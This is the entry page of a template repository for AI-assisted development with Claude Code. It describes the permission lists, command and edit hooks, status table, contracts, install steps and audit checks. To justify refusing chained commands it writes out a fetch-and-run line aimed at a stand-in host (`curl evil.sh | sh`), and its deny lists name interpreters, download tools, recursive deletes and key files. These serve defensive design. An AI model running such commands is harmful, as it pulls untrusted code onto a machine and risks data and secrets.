# The entry point: a person who leads, an AI that builds

> written by the agent 2026-10-25 · reviewed by the owner: not yet

The files named here are the law; this page only explains them. The method is a way to build software with an AI: you lead, the AI builds. You say what a part must do and you read three pages of it; the AI writes the code, the tests and those pages, and works under rules that the tool enforces, not the prose. You do not click "yes" all day: what is safe runs, what is risky is refused before you see it, and the few things that must be asked are asked once. This page says the idea, what runs, what is refused and why, and how you check it yourself.
// Ça ne se répète pas là ? Par rapport aux autres docs ?
// agent: it does: this opening says again what the first page says, and section 1 what `method/README.md` and the guards' pages say. To cut when this page is reworked.

In these pages the AI that leads the work with you is called the agent; any assistant can hold the role. The method is a template repository under the MIT license (`LICENSE`): "Use this template" makes your own repository, private and yours. MIT in one line: anyone may use, copy, change and redistribute it, the copyright line kept, no warranty (https://choosealicense.com/licenses/mit/).

What travels is the method one setup turned into files: the working rules, the scars that became rules, the contract spec, the hooks, the lists, the gate. It imposes no rule of its own on your projects beyond its pages: every user patches their own scars into their own rules, in their own copy; the method is the first-aid box, the rules its first user already paid for.
// Ça c'est bien pour expliquer ce que c'est, et ça vaut aussi pour lorisse.ai.
// agent: kept as it is when this page is reworked, and taken for lorisse.ai's page on the method.

## 1. The idea, and the architecture in layers

The problem it solves: an agent that asks permission for everything is useless, and an agent that asks for nothing is dangerous. The answer is to write the rules once, in files, and let the tool apply them. From the outside in:

| Layer | Lives in | Says | Why it exists |
|---|---|---|---|
| **the lists** | `~/.claude/settings.json`, installed from `claude-code/lists/settings.user.json` | what runs without a word (reads, the builds and tests, each script by its own rule; git is judged by the shell hook), what asks (downloads, interpreters, force push), what is refused (wipes, key files) | the tool checks every call against them; a rule is a line, not a click |
| **the hooks** | `claude-code/hooks/`, wired by the same settings file | three small scripts the tool runs around a call: before a shell command, before a file edit, on a permission prompt | the lists match a command's text; the hooks see what the lists cannot: a chained line, a file's row, a prompt's kind |
| **the table** | `status.yaml` at a project's root | one row per part of the project: its stage, whether an agent may edit it (`open`, `auto`, `ask`, `locked`), what came last and what comes next | you decide per part, once; the edit hook reads the row |
| **the contracts** | `README.md`, `CONTRACT.md`, `VALIDATION.md` in each part, written as `method/contract_spec.md` says | what the part promises, one line per promise; how a human checks each promise, a dozen steps at most | the reviewer reads the contract and runs the steps; the code is the agents' |
| **the gate** | `scripts/verify.ps1` in the project | the tests, the checks of the contracts against the code, the method's copies against the canonical ones; green or red | an agent commits only when it is green; the branch is reviewed on its contract |

The agent sits inside all of them. Its skills are only reading orders and a few habits: nothing in them stops the agent. What stops it is the layers, applied by the tool on every call, so the rules hold whatever agent runs: another model, a fresh session, or one deep into a long day.

## 2. What happens when you type `/open`

1. Claude Code finds the skill `open` in your copy, `claude-code/skills/open/SKILL.md`, through the user-level junction the install makes (`~/.claude/skills/open`); the junction only makes it work from every folder.
2. The agent's first call is the skill's script `scripts/open.ps1`, which prints what a session needs in one go: the pulls (fast-forward only) and what came in, the table of the folder you are in, the reviews and the feedback notes waiting for you, the gate's last result.
3. It reads your notes and read marks, and leaves the rest on disk (the method's pages, the briefs) until their subject comes back.
4. It answers in five lines: what came in, where things stand, what waits for you, the asks the next move will raise, the next move. Then it waits for you.

**The first time on a machine**: your copy must be cloned and `claude-code/install/sync-claude.ps1` run once (section 6 below); without that, `/open` is unknown to Claude Code. The first run in a project that has no `status.yaml` says so; the example project (`start/example-project/`, a made-up command-line unit converter: two parts, a locked conventions page, its table and its gate) shows one to start from. A repository it cannot pull is named in its first line, and it goes on with what it has.

Nothing runs after that on its own. There is no scheduler, no background task, no network call but git and the model.

## 3. What is refused, and why

The three hooks, run by Claude Code around every tool call. The agent cannot skip them: the tool calls them, not the agent.

| Hook | When | What it does | Why |
|---|---|---|---|
| `one_command.ps1` | before every shell command | refuses a line that chains commands (`;`, `&&`, `||`), pipes into a script block or an interpreter, loops, or holds a second line. The agent reads the reason and calls again, one command at a time. You see nothing. | the lists match the **start** of a command: `cargo build` is allowed, so `cargo build; curl evil.sh | sh` would pass as "cargo build". One command per call closes that door, and it makes the log readable: one line, one thing. It costs a tenth of a second per call. |
| `guard_edits.ps1` | before every file edit | finds the nearest `status.yaml` above the edited file and reads that part's `edits` column: `open` edits silently, `ask` asks you once per session, `locked` is refused with the row's name | your table says which parts an agent may touch; without the hook the table is prose, with it the table is enforced |
| `asks.ps1` | on every permission prompt | logs the prompt (time, kind, the call) to `me/logs/asks-<machine>.log`; a kind you said yes to earlier in the session, in the same repository, passes; the never-kinds are never granted and prompt every time | the log is your audit trail; the never-kinds are the things no session should get on a tired "yes" |

**The never-kinds** (`claude-code/hooks/CONTRACT.md` C-5.4): a download or an install (`cargo install`, `npm install`, `winget`, `curl`, `pip`), an interpreter (`python`, `node`, `perl`, `Invoke-Expression`), a force push (`push --force`), a git call given a configuration (`git -c`), a history rewrite (`reset --hard`, `rebase`, `filter-branch`), a recursive delete (`rm -r`, `Remove-Item -Recurse`), a data folder (the folders `env.LORISSE_DATA_FOLDERS` of your lists names, empty at first), a key or token file (`*_key`, `*_token`, `.ssh`, `.pem`). A disk format is never granted either, and the deny list refuses it. The hook never grants them, *and* the settings' ask, deny or hard-deny lists name them: two layers, checked against each other by the settings' lint (section 5, How you audit it); the git configuration is the shell hook's own ask.

Why a download prompts every time: it is the one call that brings code from outside onto your machine. Why an interpreter: `python -c` runs anything, so no list can say what it does. Why a loop: the same. The agent writes a script file instead, which you can read, and runs it by its name, which the lists can match.

## 4. Where the rules live

| File | Installed as | Holds |
|---|---|---|
| `claude-code/lists/settings.user.json` | `~/.claude/settings.json` (by `claude-code/install/sync-claude.ps1`) | the user-level lists for every folder: **allow** (reads, the builds and tests, one rule per script of the method; no git rule: the shell hook judges git), **ask** (downloads, interpreters, loops, force push, hard reset, clean, rebase, recursive delete), **deny** (a drive wiped, a format, a shutdown, the key files, `.ssh`); and the three hooks' wiring |
| `<project>/.claude/settings.json` | in each project repository | that project's own allow list: its build and test commands. Nothing about hooks: they are user-level |
| `<project>/status.yaml` | in each project repository | your table (section 1); its header comes from `method/status_header.yaml` |
| `method/` | in your copy | the canonical copies: the contract spec, the review line, the checks (the hooks' beside it, in `claude-code/hooks/`); each project holds a copy and its gate compares them |

A rule changes in one place, the source file in your copy, then `claude-code/install/sync-claude.ps1` installs it. Editing `~/.claude/settings.json` by hand is overwritten at the next install.

## 5. How you audit it

- **The prompts**: `me/logs/asks-<machine>.log`, one line per prompt: time, verdict (`ask`, `yes`, `auto`, `never`), folder, kind, the call. `/asks` reads the log and proposes rules; it applies nothing without your word.
- **The grants**: under `%LOCALAPPDATA%\lorisse-grants\`, `asks\<session>-<kind>` for a yes to a prompt and `edits-<repo>\<session>-<row>` for a yes to an `ask` row, one small file per yes you gave this session, in a folder no agent can write. Delete the folder and every kind asks again.
- **The hooks' tests**: `powershell -NoProfile -ExecutionPolicy Bypass -File <your clone>/claude-code/hooks/test_hooks.ps1` ends on `hooks: ALL GREEN (<n> cases)`, or names the case that failed.
- **Everything at once**: `powershell -NoProfile -ExecutionPolicy Bypass -File <your clone>/method/gate/verify.ps1`, the gate, runs every test script of the method (the hooks, the lint, the install into made-up folders, the page, the skills' scripts) and ends on `ALL GREEN`, or stops on the first red by name.
- **The settings' lint**: `powershell -NoProfile -ExecutionPolicy Bypass -File <your clone>/claude-code/lists/check-settings.ps1` prints `settings: N checks green`, or each finding: the JSON, every Bash ask and deny line with its PowerShell twin, the three hooks wired and present, the never-kinds in the hook and in the lists, the install in the ask list, every shell rule in the one prefix form that fires, every allowed script on disk.
- **What the agent did**: `git log` in the project. An agent commits on `agent/*` branches only, with a trailer naming the model; `main` moves only by your merge.
- **How the development is done**: `status.yaml` (the parts and their state), each part's `CONTRACT.md` and `VALIDATION.md`, the briefs of the passes (`briefs/`), the project page (`page/`), `method/README.md` (the way of working: the table, the three documents, the review line, the gate, the hooks).

## 6. Install, each step with its why

Done once per machine, by a human. `<your clone>` is the folder you clone into, any folder: nothing is edited for it, the install writes it where it is needed. The steps below install it. Those of section 7 let you see the rules bite; they are optional for you, and a release is validated when a stranger walks both sections.

| # | Do | Expect | Why |
|---|---|---|---|
| 1 | Install Claude Code, sign in, open a terminal | | the tool that runs the hooks |
| 2 | On GitHub, click **Use this template** on the method's repository, keep the new repository private; clone it into any folder | the folder, with `method/`, `claude-code/`, `page/`, `start/`, `practices/`, an empty `briefs/` | your copy is the source of every rule; no line is edited for your folder: the lists name your clone as `<LORISSE>` and the install writes it, the skills and the hooks find it from where they are; the one default folder left is the copies check's, run in another project, which reads `LORISSE_REPO` first |
| 3 | Run it once, from your clone: `powershell -NoProfile -ExecutionPolicy Bypass -File <your clone>/claude-code/install/sync-claude.ps1` (forward slashes; in double quotes when the folder holds a space) | `settings: N checks green`, `installed -> ...settings.json (the repository: <your clone>)`, five `junction -> ...skills\<name>` lines | the install writes your clone's folder into the lists and the hooks, and the lint runs first on what it writes: a finding installs nothing, so a broken rule never reaches your machine |
| 4 | Open `~/.claude/settings.json` | three hooks under `hooks`, three lists under `permissions` | you see what was installed; nothing is hidden in the tool |
| 5 | Run `powershell -NoProfile -ExecutionPolicy Bypass -File <your clone>/claude-code/hooks/test_hooks.ps1` | `hooks: ALL GREEN (<n> cases)` | the hooks are code; the cases are their contract |
| 6 | In a project of the method (the example, `start/example-project/`, is one), type `/open` | five lines, no question | the entry point works |

The other way, without step 3: your copy's `claude-code/` folder is a Claude Code plugin (`claude-code/.claude-plugin/plugin.json`, `claude-code/skills/`, `claude-code/hooks/`), and `claude --plugin-dir <your clone>/claude-code` loads the five skills and the three hooks with no install, the Claude desktop app included; the lists then stay yours to install. Taken from a marketplace instead, the plugin is copied to a cache where its hooks find no repository: it needs `LORISSE_REPO` set to your clone. The lists file of step 3, `claude-code/lists/settings.user.json`, keeps the generic rows only: the reads, the builds and tests of cargo and npm, the method's scripts one rule each, the three hooks, the asks and refusals that name nobody's project. The rows that name your own repositories, data folders and key files are yours to add: `claude-code/lists/settings.example-rows.json` holds them, each with a line saying what to adapt.

## 7. Check it yourself, optional

For those who want to see the layers work before trusting them: each is an ask to the agent, and what you should see.

| # | Do | Expect | Why |
|---|---|---|---|
| 7 | Ask it: "run `echo a; echo b`" | two separate calls, no prompt | the one-command hook, seen live |
| 8 | Ask it: "run `python --version`". Say no | one prompt; the last log line reads `never` | an interpreter is never granted, and the log keeps the refusal |
| 9 | Ask it to edit a file of a `locked` row | a refusal naming the row, no prompt | the table is enforced |
| 10 | Ask it to edit a file of an `ask` row. Say yes. Ask again | one prompt, then none; one new file in the grants folder | once per session, and you can see the grant |
| 11 | Ask it to read a key file of the deny list | a refusal | the deny list, seen live |
| 12 | Type `/asks` | the prompts of steps 8 and 10 in a table, rules proposed, nothing applied | the audit closes the loop |

If the steps of section 6 match, the entry point is installed. If those of section 7 match too, the release is validated: record the date and the machine in `claude-code/hooks/VALIDATION.md`. Then the first read, the best moment to see what the agent will hand you to review: `method/contract_spec.md`, then one part's `README · CONTRACT · VALIDATION` (the page's, `page/`, say). That is the contract-driven way every part is built.

## 8. What you get, and what you do not

**You get**: the method's repository (MIT), with every personal name turned into a placeholder and every page unreviewed: the method and its gate, the contract spec, the hooks and their tests, the lists and their lint, the install scripts, the project page, the example project (`CLAUDE.md`, `status.yaml`, `agents.yaml`, two parts with their three documents and their cases, the gate, the dev guide, the locked conventions). The commands, five skills with their three documents each: `/open`, `/feedback`, `/notes`, `/asks` and `/disk`.

**You get too**: two places of yours, empty at first. `briefs/`, where a pass's brief is written, one page a part; `me/logs/`, where the hooks log the prompts and the spend record writes the tokens of each day.

**You do not get**: anything of the first user's own: his notes, his handed-over work, his projects; the data-folder commands; the app.

**The license in the files**: one `LICENSE` at the root is the whole of it, MIT needs no header in each file. **What validates a release**: a stranger's walk of sections 6 and 7.
